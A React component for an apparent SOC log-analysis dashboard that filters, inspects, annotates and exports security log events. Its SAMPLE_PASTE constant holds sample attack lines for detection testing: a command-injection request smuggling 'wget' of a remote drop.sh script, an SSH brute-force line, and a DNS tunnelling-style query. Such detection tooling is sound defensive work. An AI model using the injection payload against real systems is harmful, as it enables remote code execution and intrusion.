import React, { useMemo, useRef, useState } from 'react';
import {
  Check,
  Copy,
  Download,
  FileUp,
  Plus,
  Search,
  Trash2,
  X,
} from 'lucide-react';
import { LogEvent, LogSource, SeverityLevel } from '../types/soc';
import { downloadTextFile } from '../utils/logEngine';
import { VoiceNoteRecorder } from './VoiceNoteRecorder';

interface LogAnalysisViewProps {
  events: LogEvent[];
  selectedEventId: string | null;
  onSelectEvent: (id: string) => void;
  analystNotes: Record<string, string>;
  onUpdateAnalystNote: (eventId: string, note: string) => void;
  onIngestRawLogs: (rawText: string) => number;
  showIngestPanel: boolean;
  onToggleIngestPanel: (open: boolean) => void;
  customLogCount: number;
  onClearCustomLogs: () => void;
  onNotify: (msg: string) => void;
}

const SEVERITY_COLORS: Record<SeverityLevel, string> = {
  critical: 'text-red-600 dark:text-red-400',
  high: 'text-amber-600 dark:text-amber-400',
  medium: 'text-sky-600 dark:text-sky-400',
  low: 'text-slate-600 dark:text-slate-300',
  info: 'text-emerald-600 dark:text-emerald-400',
};

const SOURCE_OPTIONS: Array<{ value: LogSource | 'all'; label: string }> = [
  { value: 'all', label: 'All Sources' },
  { value: 'nginx_access.log', label: 'Nginx' },
  { value: 'auth.log', label: 'OpenSSH' },
  { value: 'sysmon_edr.json', label: 'Sysmon EDR' },
  { value: 'zeek_dns.log', label: 'Zeek DNS' },
  { value: 'custom_ingest.log', label: 'Custom' },
];

const SEVERITY_OPTIONS: Array<{ value: SeverityLevel | 'all'; label: string }> = [
  { value: 'all', label: 'All' },
  { value: 'critical', label: 'Critical' },
  { value: 'high', label: 'High' },
  { value: 'medium', label: 'Medium' },
  { value: 'info', label: 'Benign' },
];

const SAMPLE_PASTE = `198.51.100.77 - - [14/Oct/2026:03:02:11 +0000] "GET /api/v1/export?report_id=99%3Bwget+http://45.142.212.61/drop.sh HTTP/1.1" 200 12 "-" "curl/8.4.0"
Oct 14 03:03:04 web-prod-02 sshd[31004]: Failed password for invalid user admin from 198.51.100.77 port 51204 ssh2
1760410999.210 Cz8nL12x 10.24.12.18 53110 10.24.1.53 53 udp 0.031 a9f8c7d6e5b4a3c2d1e0f9a8b7.cdn-telemetry-update.net TXT NOERROR`;

export const LogAnalysisView: React.FC<LogAnalysisViewProps> = ({
  events,
  selectedEventId,
  onSelectEvent,
  analystNotes,
  onUpdateAnalystNote,
  onIngestRawLogs,
  showIngestPanel,
  onToggleIngestPanel,
  customLogCount,
  onClearCustomLogs,
  onNotify,
}) => {
  const [searchQuery, setSearchQuery] = useState('');
  const [sourceFilter, setSourceFilter] = useState<LogSource | 'all'>('all');
  const [severityFilter, setSeverityFilter] = useState<SeverityLevel | 'all'>('all');
  const [rawPaste, setRawPaste] = useState('');
  const [copiedId, setCopiedId] = useState<string | null>(null);
  const fileInputRef = useRef<HTMLInputElement | null>(null);

  const filteredEvents = useMemo(() => {
    const q = searchQuery.trim().toLowerCase();
    return events.filter((ev) => {
      if (sourceFilter !== 'all' && ev.source !== sourceFilter) return false;
      if (severityFilter !== 'all') {
        if (severityFilter === 'info') {
          if (ev.severity !== 'info' && ev.severity !== 'low') return false;
        } else if (ev.severity !== severityFilter) {
          return false;
        }
      }
      if (!q) return true;
      return (
        ev.id.toLowerCase().includes(q) ||
        ev.summary.toLowerCase().includes(q) ||
        ev.raw.toLowerCase().includes(q) ||
        ev.srcIp.toLowerCase().includes(q) ||
        ev.host.toLowerCase().includes(q) ||
        (ev.mitreId && ev.mitreId.toLowerCase().includes(q)) ||
        ev.user.toLowerCase().includes(q)
      );
    });
  }, [events, searchQuery, sourceFilter, severityFilter]);

  const activeEvent = useMemo(() => {
    if (selectedEventId) {
      const found = events.find((e) => e.id === selectedEventId);
      if (found) return found;
    }
    return filteredEvents[0] ?? events[0] ?? null;
  }, [events, filteredEvents, selectedEventId]);

  const handleCopyRaw = async (ev: LogEvent) => {
    try {
      await navigator.clipboard.writeText(ev.raw);
      setCopiedId(ev.id);
      setTimeout(() => setCopiedId(null), 1600);
    } catch {
      onNotify('Clipboard unavailable in this browser context.');
    }
  };

  const handleExportEvidenceJson = () => {
    const payload = {
      exported_at_utc: new Date().toISOString(),
      filter_count: filteredEvents.length,
      events: filteredEvents.map((ev) => ({
        ...ev,
        analystNote: analystNotes[ev.id] ?? ev.analystNote ?? '',
      })),
    };
    downloadTextFile(
      'drumline_ii_evidence_bundle.json',
      JSON.stringify(payload, null, 2),
      'application/json;charset=utf-8'
    );
    onNotify('Exported filtered forensic evidence JSON.');
  };

  const handleFileUpload = (e: React.ChangeEvent<HTMLInputElement>) => {
    const file = e.target.files?.[0];
    if (!file) return;
    const reader = new FileReader();
    reader.onload = () => {
      const text = typeof reader.result === 'string' ? reader.result : '';
      if (text.trim()) {
        const added = onIngestRawLogs(text);
        onToggleIngestPanel(false);
        onNotify(`Ingested and analyzed ${added} custom log lines from ${file.name}.`);
      }
    };
    reader.readAsText(file);
    e.target.value = '';
  };

  const handleAnalyzePaste = () => {
    if (!rawPaste.trim()) return;
    const added = onIngestRawLogs(rawPaste);
    setRawPaste('');
    onToggleIngestPanel(false);
    onNotify(`Parsed and evaluated ${added} custom log records against active rules.`);
  };

  return (
    <div className="space-y-6">
      {/* Header & Actions */}
      <div className="flex flex-col md:flex-row md:items-end justify-between gap-4 pb-5 border-b border-slate-200 dark:border-slate-800/80">
        <div className="space-y-1.5">
          <div className="text-xs font-medium text-slate-500 dark:text-slate-400 tabular-nums">
            {filteredEvents.length} of {events.length} records shown · Multi-source forensic telemetry
          </div>
          <h1 className="font-display text-2xl font-bold tracking-tight text-slate-900 dark:text-white">
            Raw Log Analysis & Evidence Notes
          </h1>
        </div>

        <div className="flex flex-wrap items-center gap-2.5 shrink-0">
          {customLogCount > 0 && (
            <button
              type="button"
              onClick={onClearCustomLogs}
              className="glass-btn px-3 py-2 text-xs text-red-600 dark:text-red-400"
            >
              <Trash2 className="w-3.5 h-3.5" />
              <span>Clear Custom ({customLogCount})</span>
            </button>
          )}
          <button
            type="button"
            onClick={() => onToggleIngestPanel(!showIngestPanel)}
            className="glass-btn px-3.5 py-2 text-xs"
          >
            <Plus className="w-3.5 h-3.5" />
            <span>Ingest Raw Logs</span>
          </button>
          <button
            type="button"
            onClick={handleExportEvidenceJson}
            className="glass-btn px-3.5 py-2 text-xs"
          >
            <Download className="w-3.5 h-3.5" />
            <span>Export JSON Evidence</span>
          </button>
        </div>
      </div>

      {/* Collapsible Custom Log Ingestion Panel */}
      {showIngestPanel && (
        <div className="p-6 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 space-y-4">
          <div className="flex items-start justify-between gap-4">
            <div>
              <h2 className="font-display text-base font-semibold text-slate-900 dark:text-white">
                Ingest & Analyze Raw Log Dataset
              </h2>
              <p className="text-xs text-slate-500 dark:text-slate-400 mt-0.5">
                Paste raw Nginx, OpenSSH, Sysmon JSON, or Zeek DNS lines—or upload a `.log` / `.txt` file—to run Drumline II detection rules immediately.
              </p>
            </div>
            <button
              type="button"
              onClick={() => onToggleIngestPanel(false)}
              aria-label="Close ingest panel"
              className="p-1.5 text-slate-400 hover:text-slate-700 dark:hover:text-white rounded-lg"
            >
              <X className="w-4 h-4" />
            </button>
          </div>

          <textarea
            value={rawPaste}
            onChange={(e) => setRawPaste(e.target.value)}
            rows={5}
            placeholder="Paste one raw log record per line..."
            className="w-full rounded-lg bg-slate-50 dark:bg-[#0A0F1A] border border-slate-200 dark:border-slate-800 px-3.5 py-3 font-mono text-xs text-slate-900 dark:text-slate-100 placeholder:text-slate-400 focus:outline-none focus:ring-2 focus:ring-blue-500"
          />

          <div className="flex flex-wrap items-center justify-between gap-3">
            <div className="flex flex-wrap items-center gap-2.5">
              <input
                ref={fileInputRef}
                type="file"
                accept=".log,.txt,.json,.csv"
                onChange={handleFileUpload}
                className="hidden"
              />
              <button
                type="button"
                onClick={() => fileInputRef.current?.click()}
                className="glass-btn px-3.5 py-2 text-xs"
              >
                <FileUp className="w-3.5 h-3.5" />
                <span>Upload Log File</span>
              </button>
              <button
                type="button"
                onClick={() => setRawPaste(SAMPLE_PASTE)}
                className="glass-btn px-3.5 py-2 text-xs"
              >
                <span>Load Sample Attack Lines</span>
              </button>
            </div>

            <button
              type="button"
              onClick={handleAnalyzePaste}
              disabled={!rawPaste.trim()}
              className="glass-btn-primary px-4 py-2 text-xs disabled:opacity-45 disabled:cursor-not-allowed"
            >
              <span>Run Detection Engine</span>
            </button>
          </div>
        </div>
      )}

      {/* Search & Segmented Filter Toolbar */}
      <div className="flex flex-col xl:flex-row xl:items-center justify-between gap-3">
        <div className="relative flex-1 max-w-md">
          <Search className="w-4 h-4 text-slate-400 absolute left-3.5 top-1/2 -translate-y-1/2 pointer-events-none" />
          <input
            type="text"
            value={searchQuery}
            onChange={(e) => setSearchQuery(e.target.value)}
            placeholder="Search IP, command, MITRE ID, hostname, or raw payload..."
            className="w-full pl-10 pr-4 py-2 text-sm rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/90 text-slate-900 dark:text-slate-100 placeholder:text-slate-400 focus:outline-none focus:ring-2 focus:ring-blue-500"
          />
        </div>

        <div className="flex flex-wrap items-center gap-3">
          {/* Severity Segmented Filter */}
          <div
            className="inline-flex items-center p-1 rounded-xl bg-slate-200/70 dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80"
            role="group"
            aria-label="Filter by severity"
          >
            {SEVERITY_OPTIONS.map((opt) => (
              <button
                key={opt.value}
                type="button"
                onClick={() => setSeverityFilter(opt.value)}
                className={`px-3 py-1.5 text-xs font-medium rounded-lg transition-all whitespace-nowrap ${
                  severityFilter === opt.value
                    ? 'bg-white dark:bg-white/[0.11] text-slate-900 dark:text-white shadow-xs'
                    : 'text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200'
                }`}
              >
                {opt.label}
              </button>
            ))}
          </div>

          {/* Source Segmented Filter */}
          <div
            className="inline-flex items-center p-1 rounded-xl bg-slate-200/70 dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 overflow-x-auto max-w-full"
            role="group"
            aria-label="Filter by log source"
          >
            {SOURCE_OPTIONS.map((opt) => (
              <button
                key={opt.value}
                type="button"
                onClick={() => setSourceFilter(opt.value)}
                className={`px-2.5 py-1.5 text-xs font-medium rounded-lg transition-all whitespace-nowrap ${
                  sourceFilter === opt.value
                    ? 'bg-white dark:bg-white/[0.11] text-slate-900 dark:text-white shadow-xs'
                    : 'text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200'
                }`}
              >
                {opt.label}
              </button>
            ))}
          </div>
        </div>
      </div>

      {/* Main Split: Log Table + Right Evidence Inspector */}
      <div className="grid grid-cols-1 xl:grid-cols-12 gap-6 items-start">
        {/* Log Stream Table */}
        <div className="xl:col-span-7 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 overflow-hidden">
          <div className="overflow-x-auto max-h-[640px] overflow-y-auto">
            <table className="w-full text-left border-collapse">
              <thead className="sticky top-0 z-10 bg-slate-50 dark:bg-[#141C2E] border-b border-slate-200 dark:border-slate-800/90 text-xs font-medium text-slate-500 dark:text-slate-400">
                <tr>
                  <th className="py-3 pl-5 pr-2">ID / Time</th>
                  <th className="py-3 px-2">Severity</th>
                  <th className="py-3 px-2">Event Summary</th>
                  <th className="py-3 pl-2 pr-5 text-right">Source IP</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-100 dark:divide-slate-800/70 text-xs">
                {filteredEvents.length === 0 ? (
                  <tr>
                    <td colSpan={4} className="py-12 text-center text-slate-500 dark:text-slate-400">
                      No log entries match your active search or filter criteria.
                    </td>
                  </tr>
                ) : (
                  filteredEvents.map((ev) => {
                    const isSelected = activeEvent?.id === ev.id;
                    return (
                      <tr
                        key={ev.id}
                        onClick={() => onSelectEvent(ev.id)}
                        className={`cursor-pointer transition-colors ${
                          isSelected
                            ? 'bg-blue-500/[0.09] dark:bg-blue-500/[0.12]'
                            : 'hover:bg-slate-50 dark:hover:bg-white/[0.025]'
                        }`}
                      >
                        <td className="py-3 pl-5 pr-2 font-mono whitespace-nowrap tabular-nums">
                          <div className="font-medium text-slate-900 dark:text-slate-100">{ev.id}</div>
                          <div className="text-[11px] text-slate-500 dark:text-slate-400">
                            {ev.timestamp.slice(11, 19)}Z
                          </div>
                        </td>
                        <td className="py-3 px-2 whitespace-nowrap">
                          <div className={`font-semibold capitalize ${SEVERITY_COLORS[ev.severity]}`}>
                            {ev.severity}
                          </div>
                          <div className="text-[11px] font-mono text-slate-400 dark:text-slate-500">
                            {ev.mitreId ?? ev.source.split('.')[0]}
                          </div>
                        </td>
                        <td className="py-3 px-2 text-slate-700 dark:text-slate-200 max-w-[260px]">
                          <div className="truncate font-medium">{ev.summary}</div>
                          <div className="text-[11px] text-slate-500 dark:text-slate-400 truncate">
                            {ev.host} · {ev.phase}
                          </div>
                        </td>
                        <td className="py-3 pl-2 pr-5 font-mono text-right text-slate-600 dark:text-slate-300 whitespace-nowrap tabular-nums">
                          {ev.srcIp}
                        </td>
                      </tr>
                    );
                  })
                )}
              </tbody>
            </table>
          </div>
        </div>

        {/* Forensic Evidence Inspector */}
        <div className="xl:col-span-5 rounded-xl bg-white dark:bg-[#111726] border border-slate-200 dark:border-slate-800/80 p-6 space-y-5 sticky top-20">
          {activeEvent ? (
            <>
              <div className="flex items-start justify-between gap-4 pb-4 border-b border-slate-200 dark:border-slate-800/80">
                <div className="space-y-1">
                  <div className="flex items-center gap-2 text-xs font-mono text-slate-500 dark:text-slate-400 tabular-nums">
                    <span className="font-semibold text-slate-900 dark:text-white">{activeEvent.id}</span>
                    <span aria-hidden="true">·</span>
                    <span>{activeEvent.source}</span>
                    <span aria-hidden="true">·</span>
                    <span className={`font-semibold capitalize ${SEVERITY_COLORS[activeEvent.severity]}`}>
                      {activeEvent.severity}
                    </span>
                  </div>
                  <h2 className="font-display text-base font-semibold text-slate-900 dark:text-white leading-snug">
                    {activeEvent.summary}
                  </h2>
                </div>

                <button
                  type="button"
                  onClick={() => handleCopyRaw(activeEvent)}
                  className="glass-btn px-2.5 py-1.5 text-xs"
                  title="Copy raw log line"
                >
                  {copiedId === activeEvent.id ? (
                    <>
                      <Check className="w-3.5 h-3.5 text-emerald-500" />
                      <span>Copied</span>
                    </>
                  ) : (
                    <>
                      <Copy className="w-3.5 h-3.5" />
                      <span>Copy</span>
                    </>
                  )}
                </button>
              </div>

              {/* Structured Metadata Grid */}
              <dl className="grid grid-cols-2 gap-x-4 gap-y-3 text-xs">
                <div>
                  <dt className="text-slate-500 dark:text-slate-400">Timestamp (UTC)</dt>
                  <dd className="font-mono text-slate-900 dark:text-slate-100 mt-0.5 tabular-nums">
                    {activeEvent.timestamp}
                  </dd>
                </div>
                <div>
                  <dt className="text-slate-500 dark:text-slate-400">Host Asset</dt>
                  <dd className="font-mono text-slate-900 dark:text-slate-100 mt-0.5 truncate">
                    {activeEvent.host}
                  </dd>
                </div>
                <div>
                  <dt className="text-slate-500 dark:text-slate-400">Source → Destination</dt>
                  <dd className="font-mono text-slate-900 dark:text-slate-100 mt-0.5 tabular-nums">
                    {activeEvent.srcIp} → {activeEvent.destIp}
                  </dd>
                </div>
                <div>
                  <dt className="text-slate-500 dark:text-slate-400">Account / MITRE</dt>
                  <dd className="font-mono text-slate-900 dark:text-slate-100 mt-0.5">
                    {activeEvent.user} · {activeEvent.mitreId ?? 'None'}
                  </dd>
                </div>
              </dl>

              {/* Raw Payload Block */}
              <div className="space-y-1.5">
                <div className="text-xs font-medium text-slate-500 dark:text-slate-400">
                  Raw Telemetry Record
                </div>
                <pre className="p-3.5 rounded-lg bg-slate-950 text-slate-200 font-mono text-[11px] leading-relaxed overflow-x-auto whitespace-pre-wrap break-all border border-slate-800">
                  {activeEvent.raw}
                </pre>
              </div>

              {/* Extracted IOCs */}
              {activeEvent.iocs && activeEvent.iocs.length > 0 && (
                <div className="space-y-1.5">
                  <div className="text-xs font-medium text-slate-500 dark:text-slate-400">
                    Extracted Indicators of Compromise (IOCs)
                  </div>
                  <div className="font-mono text-xs text-amber-700 dark:text-amber-300 space-y-1">
                    {activeEvent.iocs.map((ioc) => (
                      <div key={ioc} className="break-all">
                        • {ioc}
                      </div>
                    ))}
                  </div>
                </div>
              )}

              {/* Editable Analyst Forensic Note + Voice-to-Text Recorder */}
              <div className="space-y-2.5 pt-3 border-t border-slate-200 dark:border-slate-800/80">
                <label
                  htmlFor="analyst-note-input"
                  className="block text-xs font-medium text-slate-700 dark:text-slate-300"
                >
                  Analyst Forensic Notes (included in formal report export)
                </label>

                <VoiceNoteRecorder
                  eventId={activeEvent.id}
                  onNotify={onNotify}
                  onTranscriptReady={(transcript) => {
                    const existing = (
                      analystNotes[activeEvent.id] ??
                      activeEvent.analystNote ??
                      ''
                    ).trim();
                    const stamp = new Date().toISOString().slice(11, 16);
                    const entry = `[Voice ${stamp} UTC] ${transcript}`;
                    const merged = existing ? `${existing}\n${entry}` : entry;
                    onUpdateAnalystNote(activeEvent.id, merged);
                  }}
                />

                <textarea
                  id="analyst-note-input"
                  rows={4}
                  value={analystNotes[activeEvent.id] ?? activeEvent.analystNote ?? ''}
                  onChange={(e) => onUpdateAnalystNote(activeEvent.id, e.target.value)}
                  placeholder="Type or record voice findings — investigative context, pivot clues, or containment verification..."
                  className="w-full rounded-lg bg-slate-50 dark:bg-[#0A0F1A] border border-slate-200 dark:border-slate-800 px-3 py-2.5 text-xs text-slate-900 dark:text-slate-100 placeholder:text-slate-400 focus:outline-none focus:ring-2 focus:ring-blue-500 leading-relaxed"
                />
              </div>
            </>
          ) : (
            <div className="py-12 text-center text-xs text-slate-500 dark:text-slate-400">
              Select a log record on the left to inspect its raw evidence and forensic notes.
            </div>
          )}
        </div>
      </div>
    </div>
  );
};
